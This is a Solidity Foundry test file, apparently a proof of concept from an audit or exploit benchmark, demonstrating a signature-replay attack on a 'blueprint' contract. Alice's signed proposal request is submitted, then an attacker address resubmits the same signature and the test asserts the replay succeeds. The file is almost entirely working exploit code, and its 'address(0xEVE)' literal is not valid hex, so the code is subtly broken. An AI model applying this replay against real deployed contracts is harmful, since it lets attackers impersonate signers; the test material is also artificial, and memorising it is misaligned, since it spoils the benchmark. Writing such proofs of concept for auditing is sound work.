// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_562_L00_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    address alice;
    address eve = address(0xEVE);
    bytes32 projId = keccak256("replay-project");
    string base64RecParam = "recParam";
    string serverURL = "serverURL";

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        _victim(alice);
        _attacker(eve);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes memory sig = _signProposal();

        // Alice's legitimate confirmed transaction
        vm.prank(alice);
        blueprint.createProjectIDAndProposalRequestWithSig(projId, base64RecParam, serverURL, sig);

        // Eve replays the same signature from a fresh EOA
        vm.prank(eve);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector,
                projId,
                base64RecParam,
                serverURL,
                sig
            )
        );
        assertTrue(ok, "replay should succeed");
    }

    function _signProposal() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestProposalDigest(projId, base64RecParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
